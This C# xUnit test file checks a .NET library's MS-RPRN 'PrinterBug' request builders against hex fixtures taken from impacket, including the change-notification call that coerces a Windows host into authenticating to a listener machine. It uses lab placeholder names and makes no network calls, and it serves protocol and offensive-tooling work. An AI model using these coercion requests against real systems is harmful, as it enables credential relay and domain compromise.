using DotNetPacket.Protocols.Dcerpc;
using Xunit;

namespace DotNetPacket.Core.Tests;

/// <summary>
/// Known-answer tests for <see cref="Rprn"/> — the MS-RPRN (Print System Remote
/// Protocol) PrinterBug coercion request-body builders (RpcOpenPrinter,
/// RpcOpenPrinterEx, RpcRemoteFindFirstPrinterChangeNotificationEx).
///
/// Each expected blob was produced offline (no network) by stock impacket 0.13.1:
/// instantiate the request NDRCALL, set exactly the fields the matching
/// <c>hRpc*</c> helper / printerbug.py sets, and call <c>.getData()</c>. The python
/// snippet is in a comment above each fixture.
///
/// Two deterministic normalisations are applied to impacket's bytes so a stable
/// literal can be baked (both documented, both lossless with respect to the wire
/// structure — the repo-wide <see cref="NdrWriter"/> scheme, same as SvcctlWrite):
///   1. ReferentID: impacket assigns heap-derived (per-run random) referent ids;
///      they are forced to this repo's sequential NdrWriter values (0x00020000,
///      0x00020004, 0x00020008, 0x0002000c) in marshalling order. (Verified: the
///      raw impacket ids vary every run, e.g. 0x0000f498 / 0x00007095 / 0x0000a170.)
///   2. Alignment pad fill: impacket fills NDR inter-field alignment pad with poison
///      bytes (0xbf, 0xab, ...); NdrWriter.Align zero-fills. Those pad slots are
///      zeroed in the fixtures. (Positions: OpenPrinter off 34; OpenPrinterEx off 34
///      and off 90.) The byte *count* and field layout are identical either way.
///
/// Lab/sample values only: target "\\TARGET", listener/client "\\LABHOST",
/// user "labuser", and a fixed synthetic 20-byte PRINTER_HANDLE 00..13.
/// </summary>
public class RprnTests
{
    // Fixed, obviously-synthetic 20-byte PRINTER_HANDLE (context handle) returned by OpenPrinter.
    private static readonly byte[] PrinterHandle =
        Convert.FromHexString("000102030405060708090a0b0c0d0e0f10111213");

    [Fact]
    public void Opnums_MatchImpacket()
    {
        // impacket rprn.py: RpcOpenPrinter.opnum=1, RpcClosePrinter.opnum=29,
        // RpcRemoteFindFirstPrinterChangeNotificationEx.opnum=65, RpcOpenPrinterEx.opnum=69.
        Assert.Equal(1, Rprn.OpnumOpenPrinter);
        Assert.Equal(29, Rprn.OpnumClosePrinter);
        Assert.Equal(65, Rprn.OpnumRemoteFindFirstPrinterChangeNotificationEx);
        Assert.Equal(69, Rprn.OpnumOpenPrinterEx);
        // PRINTER_CHANGE_ADD_JOB is the printerbug trigger flag.
        Assert.Equal(0x00000100u, Rprn.PrinterChangeAddJob);
        // SERVER_READ default access.
        Assert.Equal(0x00020002u, Rprn.ServerRead);
    }

    [Fact]
    public void BuildOpenPrinter_MatchesImpacketBytes()
    {
        // Python oracle (impacket 0.13.1, offline) — printerbug.py hRpcOpenPrinter defaults:
        //   r = rprn.RpcOpenPrinter()
        //   r['pPrinterName'] = '\\\\TARGET\x00'      # printerName = '\\\\%s\x00' % 'TARGET'
        //   r['pDatatype'] = NULL
        //   r['pDevModeContainer']['pDevMode'] = NULL
        //   r['AccessRequired'] = rprn.SERVER_READ    # 0x00020002
        //   r.getData().hex()
        // -> referent (off 0) forced 0x00020000; pad (off 34) 'bfbf' zeroed.
        const string expected =
            "00000200" +                             // pPrinterName ReferentID (seq)
            "09000000" + "00000000" + "09000000" +   // MaxCount / Offset / ActualCount = 9
            "5c005c005400410052004700450054000000" +  // "\\TARGET\0" (9 wchars)
            "0000" +                                 // align-4 pad (impacket 0xbfbf -> 0x0000)
            "00000000" +                             // pDatatype ReferentID = NULL
            "00000000" +                             // DEVMODE_CONTAINER.cbBuf = 0
            "00000000" +                             // DEVMODE_CONTAINER.pDevMode = NULL
            "02000200";                              // AccessRequired = SERVER_READ

        byte[] actual = Rprn.BuildOpenPrinter("\\\\TARGET");
        Assert.Equal(expected, Convert.ToHexString(actual).ToLowerInvariant());
    }

    [Fact]
    public void BuildRemoteFindFirstPrinterChangeNotificationEx_NullOptions_MatchesImpacketBytes()
    {
        // Python oracle (impacket 0.13.1, offline) — the printerbug coercion trigger:
        //   h = bytes(range(20))
        //   r = rprn.RpcRemoteFindFirstPrinterChangeNotificationEx()
        //   r['hPrinter'] = h
        //   r['fdwFlags'] = rprn.PRINTER_CHANGE_ADD_JOB   # 0x00000100
        //   r['fdwOptions'] = 0
        //   r['dwPrinterLocal'] = 0
        //   r['pszLocalMachine'] = '\\\\LABHOST\x00'      # attackerName = '\\\\%s\x00'
        //   r['pOptions'] = NULL
        //   r.getData().hex()
        // -> pszLocalMachine referent (off 28) forced 0x00020000; no alignment pad.
        const string expected =
            "000102030405060708090a0b0c0d0e0f10111213" + // hPrinter PRINTER_HANDLE (20 bytes)
            "00010000" +                                 // fdwFlags = PRINTER_CHANGE_ADD_JOB
            "00000000" +                                 // fdwOptions = 0
            "00000200" +                                 // pszLocalMachine ReferentID (seq)
            "0a000000" + "00000000" + "0a000000" +       // MaxCount / Offset / ActualCount = 10
            "5c005c004c004100420048004f00530054000000" + // "\\LABHOST\0" (10 wchars, 20 bytes)
            "00000000" +                                 // dwPrinterLocal = 0
            "00000000";                                  // pOptions = NULL

        byte[] actual = Rprn.BuildRemoteFindFirstPrinterChangeNotificationEx(
            PrinterHandle, Rprn.PrinterChangeAddJob, "\\\\LABHOST");
        Assert.Equal(expected, Convert.ToHexString(actual).ToLowerInvariant());
    }

    [Fact]
    public void BuildOpenPrinterEx_Level1_MatchesImpacketBytes()
    {
        // Python oracle (impacket 0.13.1, offline) — hRpcOpenPrinterEx with a level-1 SPLCLIENT_CONTAINER:
        //   r = rprn.RpcOpenPrinterEx()
        //   r['pPrinterName'] = '\\\\TARGET\x00'; r['pDatatype'] = NULL
        //   r['pDevModeContainer']['pDevMode'] = NULL; r['AccessRequired'] = rprn.SERVER_READ
        //   r['pClientInfo']['Level'] = 1; r['pClientInfo']['ClientInfo']['tag'] = 1
        //   ci = r['pClientInfo']['ClientInfo']['pClientInfo1']
        //   ci['dwSize']=28; ci['pMachineName']='\\\\LABHOST\x00'; ci['pUserName']='labuser\x00'
        //   ci['dwBuildNum']=ci['dwMajorVersion']=ci['dwMinorVersion']=ci['wProcessorArchitecture']=0
        //   r.getData().hex()
        // -> referents (off 0/60/68/72) forced seq 0x00020000/4/8/c; pads (off 34,90) zeroed.
        const string expected =
            "00000200" +                                 // pPrinterName ReferentID (seq #0)
            "09000000" + "00000000" + "09000000" +       // MaxCount/Offset/ActualCount = 9
            "5c005c005400410052004700450054000000" +      // "\\TARGET\0"
            "0000" +                                     // pad (impacket 0xbfbf -> 0)
            "00000000" +                                 // pDatatype NULL
            "00000000" +                                 // cbBuf = 0
            "00000000" +                                 // pDevMode NULL
            "02000200" +                                 // AccessRequired = SERVER_READ
            "01000000" +                                 // SPLCLIENT_CONTAINER.Level = 1
            "01000000" +                                 // CLIENT_INFO_UNION.tag = 1
            "04000200" +                                 // pClientInfo1 ReferentID (seq #1)
            "1c000000" +                                 // SPLCLIENT_INFO_1.dwSize = 28
            "08000200" +                                 // pMachineName ReferentID (seq #2)
            "0c000200" +                                 // pUserName ReferentID (seq #3)
            "00000000" +                                 // dwBuildNum
            "00000000" +                                 // dwMajorVersion
            "00000000" +                                 // dwMinorVersion
            "0000" +                                     // wProcessorArchitecture (USHORT)
            "0000" +                                     // pad (impacket 0xabab -> 0)
            "0a000000" + "00000000" + "0a000000" +       // pMachineName MaxCount/Offset/ActualCount = 10
            "5c005c004c004100420048004f00530054000000" + // "\\LABHOST\0"
            "08000000" + "00000000" + "08000000" +       // pUserName MaxCount/Offset/ActualCount = 8
            "6c006100620075007300650072000000";          // "labuser\0"

        byte[] actual = Rprn.BuildOpenPrinterEx("\\\\TARGET", "\\\\LABHOST", "labuser");
        Assert.Equal(expected, Convert.ToHexString(actual).ToLowerInvariant());
    }

    [Fact]
    public void BuildRemoteFindFirstPrinterChangeNotificationEx_WithOptions_MatchesImpacketBytes()
    {
        // Python oracle (impacket 0.13.1, offline) — populated RPC_V2_NOTIFY_OPTIONS (one type, two fields):
        //   r = rprn.RpcRemoteFindFirstPrinterChangeNotificationEx()
        //   r['hPrinter']=bytes(range(20)); r['fdwFlags']=rprn.PRINTER_CHANGE_ADD_JOB
        //   r['fdwOptions']=0; r['dwPrinterLocal']=0; r['pszLocalMachine']='\\\\LABHOST\x00'
        //   opt=rprn.RPC_V2_NOTIFY_OPTIONS(); opt['Version']=2; opt['Reserved']=0; opt['Count']=1
        //   t=rprn.RPC_V2_NOTIFY_OPTIONS_TYPE(); t['Type']=0; t['Reserved0']=0; t['Reserved1']=0
        //   t['Reserved2']=0; t['Count']=2; t['pFields']=[0,1]; opt['pTypes']=t; r['pOptions']=opt
        //   r.getData().hex()
        // -> referents (off 28/68/84/104) forced seq 0x00020000/4/8/c; no alignment pad.
        const string expected =
            "000102030405060708090a0b0c0d0e0f10111213" + // hPrinter
            "00010000" +                                 // fdwFlags = PRINTER_CHANGE_ADD_JOB
            "00000000" +                                 // fdwOptions = 0
            "00000200" +                                 // pszLocalMachine ReferentID (seq #0)
            "0a000000" + "00000000" + "0a000000" +       // MaxCount/Offset/ActualCount = 10
            "5c005c004c004100420048004f00530054000000" + // "\\LABHOST\0"
            "00000000" +                                 // dwPrinterLocal = 0
            "04000200" +                                 // pOptions ReferentID (seq #1)
            "02000000" +                                 // RPC_V2_NOTIFY_OPTIONS.Version = 2
            "00000000" +                                 // Reserved = 0
            "01000000" +                                 // Count = 1
            "08000200" +                                 // pTypes ReferentID (seq #2)
            "0000" +                                     // RPC_V2_NOTIFY_OPTIONS_TYPE.Type = 0 (USHORT)
            "0000" +                                     // Reserved0 = 0 (USHORT)
            "00000000" +                                 // Reserved1 = 0
            "00000000" +                                 // Reserved2 = 0
            "02000000" +                                 // Count = 2
            "0c000200" +                                 // pFields ReferentID (seq #3)
            "02000000" +                                 // pFields USHORT_ARRAY MaxCount = 2
            "0000" + "0100";                             // field ids 0, 1

        var options = new Rprn.RpcV2NotifyOptions
        {
            Version = 2,
            Reserved = 0,
            Type = 0,
            Reserved0 = 0,
            Reserved1 = 0,
            Reserved2 = 0,
            Fields = new ushort[] { 0, 1 },
        };
        byte[] actual = Rprn.BuildRemoteFindFirstPrinterChangeNotificationEx(
            PrinterHandle, Rprn.PrinterChangeAddJob, "\\\\LABHOST", options: options);
        Assert.Equal(expected, Convert.ToHexString(actual).ToLowerInvariant());
    }
}
